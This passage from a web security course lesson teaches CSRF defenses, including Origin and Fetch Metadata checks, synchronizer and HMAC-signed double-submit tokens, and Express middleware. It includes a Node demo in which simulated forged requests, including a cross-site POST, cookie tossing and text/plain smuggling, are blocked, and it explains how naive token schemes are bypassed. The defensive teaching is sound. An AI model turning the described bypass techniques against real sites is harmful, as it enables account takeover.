  <div class="lz-layer"><span class="lz-k">Layer 2 · Fetch Metadata &amp; Origin</span><span class="lz-v">Inspect browser-managed forbidden headers on mutating requests: under the strict same-origin default (UI and API on the same origin), reject whenever <code>Sec-Fetch-Site</code> is not <code>same-origin</code> (or <code>none</code>) and verify <code>Origin</code> (or <code>Referer</code>'s parsed origin) equals your exact allowlist (<code>https://app.labflow.vn</code>). For split-origin SPAs calling <code>api.labflow.vn</code>, allow <code>same-site</code> only when <code>Origin</code> is allowlisted and still require a CSRF token.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 3 · Unpredictable CSRF Token</span><span class="lz-v">Use <strong>Synchronizer Token Pattern</strong> (random 256-bit token stored in server session) for stateful apps, OR <strong>Signed Double-Submit Cookie</strong> (HMAC-SHA256 bound to the session + <code>__Host-</code> prefix) for stateless SPA/API flows. Always compare with <code>crypto.timingSafeEqual</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 4 · XSS hygiene (Chapter 2)</span><span class="lz-v">Every CSRF defense assumes attacker JS is not running inside your own origin. Keep React escaping, HTML sanitization (<a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3</a>), and CSP (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>) intact.</span></div>
</div>

<div class="callout warn"><strong>Architecture caveat — SPA on <code>app.labflow.vn</code> calling a separate API on <code>api.labflow.vn</code>:</strong> Remember <a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Lesson 4.2</a>: <code>https://app.labflow.vn</code> and <code>https://api.labflow.vn</code> are <strong>same-site, NOT same-origin</strong>! Therefore, rejecting every <code>Sec-Fetch-Site !== 'same-origin'</code> (as Demo 3 and the Express guard below do) is the <strong>strict default when your UI and API share one origin</strong> (for example, served behind one reverse proxy or BFF at <code>https://app.labflow.vn</code>). If your frontend lives on <code>app.labflow.vn</code> and calls a separate <code>api.labflow.vn</code>, browsers send <code>Sec-Fetch-Site: same-site</code> and <code>Origin: https://app.labflow.vn</code> — in that split-origin setup, reject <code>cross-site</code> immediately, allow <code>same-site</code> <strong>only when <code>Origin</code> matches your exact allowlist</strong> (blocking untrusted sibling subdomains like <code>promo.labflow.vn</code>), configure strict CORS (<a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Lesson 5.2</a>), and <strong>still require the CSRF token</strong>!</div>

<p><strong>Why does the <code>Origin</code> header differ between same-origin and cross-origin <code>fetch()</code> — and why can't an attacker fake it?</strong> The browser itself computes <code>Origin</code> (<code>scheme + host + port</code>) and marks it as a <em>forbidden header</em> that page JavaScript cannot overwrite. When your own app on <code>https://app.labflow.vn</code> calls <code>fetch('/api/account/email', { method: 'POST', ... })</code>, the browser stamps <code>Origin: https://app.labflow.vn</code> and <code>Sec-Fetch-Site: same-origin</code> (note: browsers usually omit <code>Origin</code> on same-origin <code>GET</code>/<code>HEAD</code>, which is fine because safe methods never mutate state). By contrast, when a script or form on <code>https://evil-promo.example</code> calls your API, the browser stamps <code>Origin: https://evil-promo.example</code> and <code>Sec-Fetch-Site: cross-site</code>; a sibling subdomain like <code>https://promo.labflow.vn</code> gets <code>Origin: https://promo.labflow.vn</code> and <code>Sec-Fetch-Site: same-site</code>; and a sandboxed <code>&lt;iframe&gt;</code> or <code>data:</code> page sends <code>Origin: null</code>. Inside a victim's browser, attacker JS can never spoof <code>Origin</code> — whereas on your own terminal, <code>curl</code> is not a browser, so you can pass any <code>-H 'Origin: ...'</code> to test how your server reacts!</p>

<p><strong>How do the two token patterns actually work under the hood?</strong> Follow both flows step by step:</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Pattern A</span><span class="lz-t">Synchronizer Token (Stateful)</span><span class="lz-d">On login, server generates a 256-bit random <code>csrfToken</code> and saves it in the user's Redis/DB session. The app sends it in a hidden form field or <code>X-CSRF-Token</code> header. Server compares submitted token vs. session token with <code>timingSafeEqual</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Why it works</span><span class="lz-t">Same-Origin Policy blocks reading</span><span class="lz-d"><code>evil-promo.example</code> (and even <code>promo.labflow.vn</code>) can send a forged form, yet the browser's Same-Origin Policy forbids it from reading LabFlow's HTML or JSON to learn the secret token.</span></div>
  <div class="lz-step"><span class="lz-k">Pattern B</span><span class="lz-t">Signed Double-Submit Cookie (Stateless)</span><span class="lz-d">Server computes <code>token = nonce + "." + HMAC(secret, sidHash + "!" + nonce)</code>, sets it in a <strong>non-HttpOnly</strong> cookie <code>__Host-csrf</code>, and SPA JS reads that cookie and echoes it in <code>X-CSRF-Token</code>. Server checks BOTH <code>cookie === header</code> AND valid HMAC signature!</span></div>
  <div class="lz-step"><span class="lz-k">Why signed?</span><span class="lz-t">Stops subdomain cookie tossing</span><span class="lz-d">Without HMAC + <code>__Host-</code>, an attacker on <code>promo.labflow.vn</code> could plant their own <code>csrf=evil123; Domain=labflow.vn</code> cookie and also send <code>X-CSRF-Token: evil123</code> (naive Double-Submit bypassed!). Signing with a server secret bound to the user's session makes forgery impossible.</span></div>
</div>

<p><strong>Why does <code>__Host-csrf</code> intentionally omit <code>HttpOnly</code> while <code>__Host-sid</code> ALWAYS keeps <code>HttpOnly</code>?</strong> Think carefully! In Double-Submit Cookie mode, your own frontend JavaScript on <code>https://app.labflow.vn</code> <em>must</em> read the CSRF cookie value so it can copy it into the <code>X-CSRF-Token</code> request header. Leaving <code>__Host-csrf</code> readable by same-origin JS does <em>not</em> weaken CSRF protection because cross-origin pages still cannot read it (Same-Origin Policy) and cannot forge a valid HMAC. Meanwhile, the real session credential <code>__Host-sid</code> stays strictly <code>HttpOnly</code> so it can never be exfiltrated via <code>document.cookie</code>.</p>

<p><strong>How does a React/SPA frontend actually fetch and attach a Synchronizer Token?</strong> On login, your backend returns <code>csrfToken</code> in the JSON body of <code>POST /auth/login</code> (as Demo 3 does), and the SPA stores it in <strong>JavaScript memory (RAM)</strong> — never in <code>localStorage</code>. Whenever the user refreshes the page (which clears RAM while the <code>HttpOnly</code> session cookie remains), the SPA calls a lightweight same-origin endpoint such as <code>GET /api/csrf-token</code> to reload the session's current token, then sends it in <code>X-CSRF-Token</code> on every mutating <code>fetch()</code> (illustrative browser snippet — not run in Node):</p>
<pre><code class="language-javascript"><span class="tok-comment">// Client-side SPA (React/JS) — how the frontend loads and sends the CSRF token</span>
<span class="tok-comment">// 1. Read csrfToken from login response, or re-fetch from GET /api/csrf-token after a page reload</span>
async function loadCsrfToken() {
  const r = await fetch('/api/csrf-token', { credentials: 'include' });
  const { csrfToken } = await r.json();
  return csrfToken; <span class="tok-comment">// keep in JS memory (RAM), never localStorage</span>
}

<span class="tok-comment">// 2. Send the token in X-CSRF-Token on every mutating request</span>
const token = await loadCsrfToken();
const res = await fetch('/api/account/email', {
  method: 'POST',
  credentials: 'include',
  headers: {
    'X-CSRF-Token': token,
    'Content-Type': 'application/json',
  },
  body: JSON.stringify({ newEmail: 'an.new@fpt.edu.vn' }),
});</code></pre>
<p>Setting <code>credentials: 'include'</code> ensures the browser attaches the <code>HttpOnly</code> <code>__Host-sid</code> cookie (required when talking to a separate API origin, and safe for same-origin too). An attacker site cannot read <code>GET /api/csrf-token</code> (blocked by Same-Origin Policy) and cannot send custom headers like <code>X-CSRF-Token</code> cross-origin without passing a strict CORS preflight.</p>

<table>
  <thead>
    <tr>
      <th>Defense mechanism</th>
      <th>Best suited for</th>
      <th>Needs server session store?</th>
      <th>Stops sibling-subdomain CSRF?</th>
      <th>Key caveat</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Synchronizer Token Pattern</strong></td>
      <td>Server-rendered apps (EJS/Thymeleaf) &amp; stateful Express/Spring session apps</td>
      <td>Yes (Redis / PostgreSQL)</td>
      <td><strong>Yes</strong> (bound to exact session)</td>
      <td>Rotate token on login to prevent pre-login token fixation</td>
    </tr>
    <tr>
      <td><strong>Signed Double-Submit Cookie</strong> (HMAC + <code>__Host-</code>)</td>
      <td>SPAs + stateless APIs using <code>HttpOnly</code> auth cookies</td>
      <td>No (server secret key only)</td>
      <td><strong>Yes</strong> (HMAC + <code>__Host-</code> stops cookie tossing)</td>
      <td>Naive <em>unsigned</em> Double-Submit is bypassable from sibling subdomains</td>
    </tr>
    <tr>
      <td><strong>Fetch Metadata (<code>Sec-Fetch-Site</code>) + <code>Origin</code></strong></td>
      <td>Every modern web app &amp; API as fast middleware</td>
      <td>No</td>
      <td><strong>Yes</strong> (strict same-origin rejects <code>same-site</code>; split-origin checks exact <code>Origin</code> allowlist)</td>
      <td>For SPA→separate API (<code>same-site</code>), allowlist exact <code>Origin</code> + keep CSRF tokens</td>
    </tr>
    <tr>
      <td><strong>Pure <code>Authorization: Bearer</code> header</strong> (token in RAM, NO auth cookies)</td>
      <td>Stateless REST APIs &amp; mobile apps</td>
      <td>No</td>
      <td><strong>Yes</strong> (browsers never auto-send custom headers)</td>
      <td>Remember <a href="/courses/web-security/learn?lessonSlug=sec-4-3-jwt">Lesson 4.3</a>: if <code>/auth/refresh</code> or <code>/auth/logout</code> uses an <code>HttpOnly</code> cookie, <em>those</em> routes still need CSRF defense!</td>
    </tr>
  </tbody>
</table>

<div class="note-ct"><strong>Real lesson from a live student production project (15/11/2026):</strong> during a security code review of an Express authentication router, a route (<code>/role</code>) was found comparing an internal secret header (<code>X-Internal-Token</code>) using JavaScript's plain <code>===</code> operator. Plain <code>===</code> exits on the very first mismatched character, leaking secret bytes subtly through response timing. The fix replaced <code>===</code> with Node's constant-time <code>crypto.timingSafeEqual</code> (checking equal byte length first). Apply that exact same habit whenever you compare CSRF tokens or HMAC signatures on your backend!</div>

<p>Now run Demo 3 (<code>chay/sec-5-1-csrf/03-phong-thu-da-lop-csrf.mjs</code>) to see our hardened LabFlow backend defeat every single attack — cross-site <code>POST</code>, sibling-subdomain XSS, <code>text/plain</code> JSON smuggling, <code>GET</code> state mutation, cross-user token replay, and unsigned cookie tossing — while letting legitimate same-origin requests succeed cleanly:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Save as chay/sec-5-1-csrf/03-phong-thu-da-lop-csrf.mjs</span>
<span class="tok-comment">// Run locally: node chay/sec-5-1-csrf/03-phong-thu-da-lop-csrf.mjs</span>
<span class="tok-comment">// Hardened LabFlow backend: SameSite=Lax + __Host- + Fetch Metadata/Origin + Synchronizer Token + Signed Double-Submit Cookie.</span>

import crypto from 'node:crypto';
import { pathToFileURL } from 'node:url';

function safeEqualText(a, b) {
  if (typeof a !== 'string' || typeof b !== 'string') return false;
  const bufA = Buffer.from(a, 'utf8');
  const bufB = Buffer.from(b, 'utf8');
  if (bufA.length !== bufB.length) return false;
  return crypto.timingSafeEqual(bufA, bufB);
}

function parseCookies(cookieHeader = '') {
  const out = {};
  for (const part of cookieHeader.split(';')) {
    const idx = part.indexOf('=');
    if (idx === -1) continue;
    const k = part.slice(0, idx).trim();
    const v = part.slice(idx + 1).trim();
    if (k) out[k] = v;
  }
  return out;
}

export function createHardenedLabFlowApp({
  hmacSecret = crypto.randomBytes(32).toString('hex'),
  allowedOrigin = 'https://app.labflow.vn',
} = {}) {
  const users = {
    an_sv: { email: 'an.sv@fpt.edu.vn', points: 100 },
    binh_sv: { email: 'binh.sv@fpt.edu.vn', points: 100 },
    hacker_sv: { email: 'hacker@evil-promo.example', points: 0 },
  };
  const bookings = new Map([
    ['42', { id: '42', owner: 'an_sv', room: 'Lab B301', status: 'ACTIVE' }],
  ]);
  const sessions = new Map(); <span class="tok-comment">// sidHash -&gt; { user, csrfToken, sidHash }</span>

  const sha256 = (s) =&gt; crypto.createHash('sha256').update(s).digest('hex');

  function signDoubleSubmitToken(sidHash) {
    const nonce = crypto.randomBytes(16).toString('base64url');
    const sig = crypto
      .createHmac('sha256', hmacSecret)
      .update(&#96;&#36;{sidHash}!&#36;{nonce}&#96;)
      .digest('base64url');
    return &#96;&#36;{nonce}.&#36;{sig}&#96;;
  }

  function verifyDoubleSubmitToken(sidHash, token) {
    if (typeof token !== 'string') return false;
    const parts = token.split('.');
    if (parts.length !== 2) return false;
    const [nonce, sig] = parts;
    if (!nonce || !sig) return false;
    const expectedSig = crypto
      .createHmac('sha256', hmacSecret)
      .update(&#96;&#36;{sidHash}!&#36;{nonce}&#96;)
      .digest('base64url');
    return safeEqualText(sig, expectedSig);
  }

  <span class="tok-comment">// Layer 2: Verify Fetch Metadata (Sec-Fetch-Site) + exact Origin match.</span>
  <span class="tok-comment">// Strict default when UI and API share one origin (app.labflow.vn). For a split-origin SPA</span>
  <span class="tok-comment">// calling api.labflow.vn, allow 'same-site' ONLY if Origin is in an allowlist and keep CSRF tokens.</span>
  function checkOriginAndFetchMetadata(headers) {
    const secFetchSite = (headers['sec-fetch-site'] || '').toLowerCase();
    if (secFetchSite &amp;&amp; secFetchSite !== 'same-origin' &amp;&amp; secFetchSite !== 'none') {
      return { ok: false, reason: &#96;Chan boi Sec-Fetch-Site=&#36;{secFetchSite}&#96; };
    }

    const origin = headers.origin;
    if (origin) {
      if (origin !== allowedOrigin) {
        return { ok: false, reason: &#96;Origin khong khop (&#36;{origin})&#96; };
      }
      return { ok: true };
    }

    const referer = headers.referer;
    if (referer) {
      try {
        if (new URL(referer).origin === allowedOrigin) return { ok: true };
      } catch {
        <span class="tok-comment">// Malformed Referer</span>
      }
      return { ok: false, reason: 'Referer khong khop allowedOrigin' };
    }

    return { ok: false, reason: 'Thieu ca Origin va Referer cho thao tac ghi' };
  }

  function handleRequest({ method, path, headers = {}, rawBody = '' }) {
    const parsed = new URL(path, allowedOrigin);
    const normHeaders = {};
    for (const [k, v] of Object.entries(headers)) normHeaders[k.toLowerCase()] = v;

    <span class="tok-comment">// 1. Login: issue __Host-sid (SameSite=Lax) + Synchronizer Token + Signed Double-Submit Cookie</span>
    <span class="tok-comment">// TODO (Practice step 2): intentionally skips Origin/Sec-Fetch-Site check — block Login CSRF here!</span>
    if (method === 'POST' &amp;&amp; parsed.pathname === '/auth/login') {
      const data = JSON.parse(rawBody || '{}');
      if (!users[data.username]) {
        return { status: 401, headers: {}, body: { error: 'Sai tai khoan' } };
      }
      const rawSid = crypto.randomBytes(32).toString('base64url');
      const sidHash = sha256(rawSid);
      const syncCsrfToken = crypto.randomBytes(32).toString('base64url');
      sessions.set(sidHash, { user: data.username, csrfToken: syncCsrfToken, sidHash });

      const signedCookieToken = signDoubleSubmitToken(sidHash);
      return {
        status: 200,
        headers: {
          'Set-Cookie': [
            &#96;__Host-sid=&#36;{rawSid}; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=28800&#96;,
            &#96;__Host-csrf=&#36;{signedCookieToken}; Path=/; Secure; SameSite=Lax; Max-Age=28800&#96;,
          ],
        },
        body: { ok: true, user: data.username, csrfToken: syncCsrfToken, signedCookieToken },
      };
    }

    <span class="tok-comment">// 2. Load session from __Host-sid</span>
    const cookies = parseCookies(normHeaders.cookie);
    const rawSid = cookies['__Host-sid'];
    const session = rawSid ? sessions.get(sha256(rawSid)) : null;
    if (!session) {
      return { status: 401, headers: {}, body: { error: 'Chua dang nhap' } };
    }

    <span class="tok-comment">// 3. Refuse state mutation via GET</span>
    if (method === 'GET' &amp;&amp; parsed.pathname === '/api/bookings/cancel') {
      return { status: 405, headers: { Allow: 'POST' }, body: { error: 'Phai dung POST de huy lich' } };
    }

    <span class="tok-comment">// 4. For every mutating request: enforce Origin/Sec-Fetch-Site + Content-Type + CSRF token</span>
    const isMutating = ['POST', 'PUT', 'PATCH', 'DELETE'].includes(method);
    if (isMutating) {
      const originCheck = checkOriginAndFetchMetadata(normHeaders);
      if (!originCheck.ok) {
        return { status: 403, headers: {}, body: { error: 'CSRF_BLOCKED_ORIGIN', detail: originCheck.reason } };
      }

      const contentType = (normHeaders['content-type'] || '').split(';')[0].trim().toLowerCase();
      if (contentType !== 'application/json') {
        return { status: 415, headers: {}, body: { error: 'Chi chap nhan Content-Type: application/json' } };
      }
    }

    <span class="tok-comment">// 5a. Synchronizer Token endpoint (constant-time comparison with session-bound token)</span>
    if (method === 'POST' &amp;&amp; parsed.pathname === '/api/account/email') {
      const sentToken = normHeaders['x-csrf-token'] || '';
      if (!safeEqualText(sentToken, session.csrfToken)) {
        return { status: 403, headers: {}, body: { error: 'CSRF_TOKEN_INVALID' } };
      }
      const data = JSON.parse(rawBody || '{}');
      users[session.user].email = data.newEmail;
      return { status: 200, headers: {}, body: { ok: true, user: session.user, newEmail: data.newEmail } };
    }

    <span class="tok-comment">// 5b. Booking cancellation using POST + Synchronizer Token</span>
    if (method === 'POST' &amp;&amp; parsed.pathname === '/api/bookings/cancel') {
      const sentToken = normHeaders['x-csrf-token'] || '';
      if (!safeEqualText(sentToken, session.csrfToken)) {
        return { status: 403, headers: {}, body: { error: 'CSRF_TOKEN_INVALID' } };
      }
      const data = JSON.parse(rawBody || '{}');
      const booking = bookings.get(String(data.id));
      if (!booking || booking.owner !== session.user) {
        return { status: 404, headers: {}, body: { error: 'Khong tim thay lich' } };
      }
      booking.status = 'CANCELLED';
      return { status: 200, headers: {}, body: { ok: true, bookingId: booking.id, status: booking.status } };
    }

    <span class="tok-comment">// 5c. Signed Double-Submit Cookie endpoint (verifies cookie === header AND valid HMAC)</span>
    if (method === 'POST' &amp;&amp; parsed.pathname === '/api/transfer-points') {
      const cookieToken = cookies['__Host-csrf'] || '';
      const headerToken = normHeaders['x-csrf-token'] || '';
      const matchesBoth = safeEqualText(cookieToken, headerToken);
      const validSignature = verifyDoubleSubmitToken(session.sidHash, cookieToken);
      if (!matchesBoth || !validSignature) {
        return { status: 403, headers: {}, body: { error: 'CSRF_DOUBLE_SUBMIT_INVALID' } };
      }
      const data = JSON.parse(rawBody || '{}');
      const amount = Number(data.points);
      users[session.user].points -= amount;
      users[data.to].points += amount;
      return { status: 200, headers: {}, body: { ok: true, from: session.user, to: data.to, transferred: amount } };
    }

    return { status: 404, headers: {}, body: { error: 'Not found' } };
  }

  return { handleRequest, getState: () =&gt; ({ users, bookings }) };
}

<span class="tok-comment">// Run live walkthrough only when executed directly (skipped when imported by test suite)</span>
if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  const app = createHardenedLabFlowApp();
  const loginAn = app.handleRequest({
    method: 'POST',
    path: '/auth/login',
    rawBody: JSON.stringify({ username: 'an_sv' }),
  });
  const loginBinh = app.handleRequest({
    method: 'POST',
    path: '/auth/login',
    rawBody: JSON.stringify({ username: 'binh_sv' }),
  });

  const sidAn = loginAn.headers['Set-Cookie'][0].split(';')[0];
  const csrfCookieAn = loginAn.headers['Set-Cookie'][1].split(';')[0];
  console.log('=== 1. SET-COOKIE AN TOAN SAU KHI DANG NHAP ===');
  console.log('Cookie phien:', loginAn.headers['Set-Cookie'][0].replace(/__Host-sid=[^;]+/, '__Host-sid=&lt;256bit&gt;'));
  console.log('Cookie CSRF :', loginAn.headers['Set-Cookie'][1].replace(/__Host-csrf=[^;]+/, '__Host-csrf=&lt;nonce.hmac&gt;'));

  console.log('&#92;n=== 2. CHAN FORM DOC CROSS-SITE VA SUBDOMAIN BI XSS ===');
  const rCross = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: sidAn,
      origin: 'https://evil-promo.example',
      'sec-fetch-site': 'cross-site',
      'content-type': 'application/json',
      'x-csrf-token': 'doan-bua',
    },
    rawBody: JSON.stringify({ newEmail: 'hacker@evil-promo.example' }),
  });
  console.log('Cross-site POST  =&gt; HTTP', rCross.status, JSON.stringify(rCross.body));

  const rSubdomain = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: sidAn,
      origin: 'https://promo.labflow.vn',
      'sec-fetch-site': 'same-site',
      'content-type': 'application/json',
    },
    rawBody: JSON.stringify({ newEmail: 'hacker@promo.labflow.vn' }),
  });
  console.log('Subdomain XSS    =&gt; HTTP', rSubdomain.status, JSON.stringify(rSubdomain.body));

  console.log('&#92;n=== 3. CHAN TEXT/PLAIN, CHAN GET HUY LICH VA CHAN DUNG NHAM TOKEN NGUOI KHAC ===');
  const rTextPlain = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: sidAn,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'text/plain',
      'x-csrf-token': loginAn.body.csrfToken,
    },
    rawBody: '{"newEmail":"hacker@evil-promo.example","pad":"="}',
  });
  console.log('Form text/plain  =&gt; HTTP', rTextPlain.status, JSON.stringify(rTextPlain.body));

  const rGetCancel = app.handleRequest({
    method: 'GET',
    path: '/api/bookings/cancel?id=42',
    headers: { cookie: sidAn },
  });
  console.log('GET huy lich     =&gt; HTTP', rGetCancel.status, JSON.stringify(rGetCancel.body));

  const rWrongUserToken = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: sidAn,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'application/json',
      'x-csrf-token': loginBinh.body.csrfToken,
    },
    rawBody: JSON.stringify({ newEmail: 'stolen@evil.example' }),
  });
  console.log('Token cua binh_sv =&gt; HTTP', rWrongUserToken.status, JSON.stringify(rWrongUserToken.body));

  console.log('&#92;n=== 4. CHAN COOKIE-TOSSING TREN SIGNED DOUBLE-SUBMIT COOKIE ===');
  const rTossed = app.handleRequest({
    method: 'POST',
    path: '/api/transfer-points',
    headers: {
      cookie: &#96;&#36;{sidAn}; __Host-csrf=fakeNonce.fakeSig&#96;,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'application/json',
      'x-csrf-token': 'fakeNonce.fakeSig',
    },
    rawBody: JSON.stringify({ to: 'hacker_sv', points: 50 }),
  });
  console.log('Cookie gia khop header nhung sai HMAC =&gt; HTTP', rTossed.status, JSON.stringify(rTossed.body));

  console.log('&#92;n=== 5. REQUEST HOP LE DI QUA CA HAI CO CHE ===');
  const rOkSync = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: sidAn,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'application/json',
      'x-csrf-token': loginAn.body.csrfToken,
    },
    rawBody: JSON.stringify({ newEmail: 'an.new@fpt.edu.vn' }),
  });
  console.log('Synchronizer Token hop le        =&gt; HTTP', rOkSync.status, JSON.stringify(rOkSync.body));

  const rOkDouble = app.handleRequest({
    method: 'POST',
    path: '/api/transfer-points',
    headers: {
      cookie: &#96;&#36;{sidAn}; &#36;{csrfCookieAn}&#96;,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'application/json',
      'x-csrf-token': loginAn.body.signedCookieToken,
    },
    rawBody: JSON.stringify({ to: 'binh_sv', points: 10 }),
  });
  console.log('Signed Double-Submit hop le      =&gt; HTTP', rOkDouble.status, JSON.stringify(rOkDouble.body));
}</code></pre>

<div class="out">=== 1. SET-COOKIE AN TOAN SAU KHI DANG NHAP ===
Cookie phien: __Host-sid=&lt;256bit&gt;; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=28800
Cookie CSRF : __Host-csrf=&lt;nonce.hmac&gt;; Path=/; Secure; SameSite=Lax; Max-Age=28800

=== 2. CHAN FORM DOC CROSS-SITE VA SUBDOMAIN BI XSS ===
Cross-site POST  =&gt; HTTP 403 {"error":"CSRF_BLOCKED_ORIGIN","detail":"Chan boi Sec-Fetch-Site=cross-site"}
Subdomain XSS    =&gt; HTTP 403 {"error":"CSRF_BLOCKED_ORIGIN","detail":"Chan boi Sec-Fetch-Site=same-site"}

=== 3. CHAN TEXT/PLAIN, CHAN GET HUY LICH VA CHAN DUNG NHAM TOKEN NGUOI KHAC ===
Form text/plain  =&gt; HTTP 415 {"error":"Chi chap nhan Content-Type: application/json"}
GET huy lich     =&gt; HTTP 405 {"error":"Phai dung POST de huy lich"}
Token cua binh_sv =&gt; HTTP 403 {"error":"CSRF_TOKEN_INVALID"}

=== 4. CHAN COOKIE-TOSSING TREN SIGNED DOUBLE-SUBMIT COOKIE ===
Cookie gia khop header nhung sai HMAC =&gt; HTTP 403 {"error":"CSRF_DOUBLE_SUBMIT_INVALID"}

=== 5. REQUEST HOP LE DI QUA CA HAI CO CHE ===
Synchronizer Token hop le        =&gt; HTTP 200 {"ok":true,"user":"an_sv","newEmail":"an.new@fpt.edu.vn"}
Signed Double-Submit hop le      =&gt; HTTP 200 {"ok":true,"from":"an_sv","to":"binh_sv","transferred":10}</div>

<p><em>Quick Node.js syntax notes:</em> (1) <code>crypto.timingSafeEqual(bufA, bufB)</code> throws if the two <code>Buffer</code> objects have different byte lengths, which is why <code>safeEqualText</code> checks <code>bufA.length !== bufB.length</code> first; (2) <code>crypto.createHmac('sha256', hmacSecret)</code> signs <code>sidHash + "!" + nonce</code> using a server-only secret key (the <code>!</code> delimiter separates the two fields unambiguously); (3) <code>import.meta.url === pathToFileURL(process.argv[1]).href</code> is the ESM idiom for "run the demo block only when launched directly, not when imported by our test file."</p>

<h3>In Node.js (Express &amp; Next.js) — and Over in Spring Boot (Java)</h3>
<p><strong>First, an urgent npm warning for Node.js developers:</strong> many older Express tutorials tell you to install the <code>csurf</code> npm package. <strong>Do NOT install <code>csurf</code></strong> — it was officially <strong>deprecated and archived in 2022</strong> due to unmaintained security and design flaws. Instead, in Express you either write a crisp ~30-line middleware (combining <code>Sec-Fetch-Site</code> + exact <code>Origin</code> + session/HMAC token just like Demo 3) or use a modern maintained library such as <code>csrf-csrf</code> (Signed Double-Submit Cookie) or <code>csrf-sync</code> (Synchronizer Token).</p>
<p>Here is how the exact defense from Demo 3 plugs into a real Express app (illustrative snippet — not run directly in this lesson; same logic as Demo 3 above):</p>

<pre><code class="language-javascript"><span class="tok-comment">// Express CSRF guard middleware (illustrative snippet; same fail-closed behavior as Demo 3)</span>
import crypto from 'node:crypto';

const SAFE_METHODS = new Set(['GET', 'HEAD', 'OPTIONS']);
const ALLOWED_ORIGINS = new Set([process.env.APP_ORIGIN || 'https://app.labflow.vn']);

function timingSafeMatch(a, b) {
  if (typeof a !== 'string' || typeof b !== 'string') return false;
  const x = Buffer.from(a, 'utf8');
  const y = Buffer.from(b, 'utf8');
  return x.length === y.length &amp;&amp; crypto.timingSafeEqual(x, y);
}

export function csrfGuard(req, res, next) {
  if (SAFE_METHODS.has(req.method)) return next();

  <span class="tok-comment">// 1. Fetch Metadata + exact Origin/Referer check (fail closed if both are missing)</span>
  <span class="tok-comment">// Strict default when UI &amp; API share one origin; if SPA calls api.labflow.vn,</span>
  <span class="tok-comment">// allow 'same-site' ONLY when Origin is in ALLOWED_ORIGINS.</span>
  const fetchSite = (req.get('sec-fetch-site') || '').toLowerCase();
  if (fetchSite &amp;&amp; fetchSite !== 'same-origin' &amp;&amp; fetchSite !== 'none') {
    return res.status(403).json({ error: 'CSRF_BLOCKED_FETCH_SITE' });
  }
  const origin = req.get('origin');
  const referer = req.get('referer');
  let sourceOrigin = null;
  if (origin) {
    sourceOrigin = origin;
  } else if (referer) {
    try { sourceOrigin = new URL(referer).origin; } catch { sourceOrigin = null; }
  }
  if (!sourceOrigin || !ALLOWED_ORIGINS.has(sourceOrigin)) {
    return res.status(403).json({ error: 'CSRF_BLOCKED_ORIGIN' });
  }

  <span class="tok-comment">// 2. Enforce strict JSON content-type on JSON API routes</span>
  if (!req.is('application/json')) {
    return res.status(415).json({ error: 'UNSUPPORTED_MEDIA_TYPE' });
  }

  <span class="tok-comment">// 3. Final gate: verify Synchronizer Token bound to req.session (issued on login)</span>
  const sent = req.get('x-csrf-token') || '';
  const expected = req.session?.csrfToken || '';
  if (!expected || !timingSafeMatch(sent, expected)) {
    return res.status(403).json({ error: 'CSRF_TOKEN_INVALID' });
  }
  return next();
}</code></pre>
<p><em>Notice how Step 1 and Step 3 fit together:</em> Step 1 checks <code>Origin</code> first, falls back to parsing <code>Referer</code>'s origin, and <strong>fails closed (403)</strong> when both are missing or untrusted (including <code>Origin: null</code>) — matching Demo 3 and the production review table below. Step 3 then enforces the per-session Synchronizer Token as the final cryptographic gate.</p>

<p><strong>What about Next.js?</strong> In the Next.js App Router, built-in <strong>Server Actions</strong> accept only <code>POST</code> requests and automatically compare the request's <code>Origin</code> header against the <code>Host</code> (or <code>X-Forwarded-Host</code>) header to block cross-site invocations by default. <em>However</em>, custom <strong>Route Handlers</strong> (<code>app/api/**/route.ts</code>) do <strong>not</strong> receive automatic CSRF protection — any cookie-authenticated <code>POST</code>/<code>PUT</code>/<code>PATCH</code>/<code>DELETE</code> Route Handler still needs the exact same <code>Sec-Fetch-Site</code> + <code>Origin</code> + CSRF token guard shown above! (See the <a href="/courses/nextjs">Next.js course</a> for more on App Router security.)</p>

<p><strong>Over in Spring Boot (Java — Spring Security 6 / Spring Boot 3):</strong> Spring Security turns CSRF protection <strong>ON by default</strong> for all mutating HTTP methods (<code>POST</code>, <code>PUT</code>, <code>PATCH</code>, <code>DELETE</code>) using <code>CsrfFilter</code> and the Synchronizer Token Pattern (<code>HttpSessionCsrfTokenRepository</code>). For server-rendered Thymeleaf forms, Thymeleaf even injects the hidden <code>_csrf</code> input automatically! When you pair Spring Boot with a React/Next.js SPA using session cookies, the official Spring Security 6 SPA guide recommends combining three pieces: (1) <code>CookieCsrfTokenRepository.withHttpOnlyFalse()</code> so same-origin SPA JS can read <code>XSRF-TOKEN</code>, (2) a small ~15-line custom handler (<code>SpaCsrfTokenRequestHandler</code>, extending <code>CsrfTokenRequestAttributeHandler</code> and delegating to <code>XorCsrfTokenRequestAttributeHandler</code> from the Spring Security Reference linked below) so form/DOM tokens keep BREACH XOR masking while raw <code>X-XSRF-TOKEN</code> headers work cleanly, and (3) a <strong><code>CsrfCookieFilter</code></strong> registered after <code>BasicAuthenticationFilter</code>. 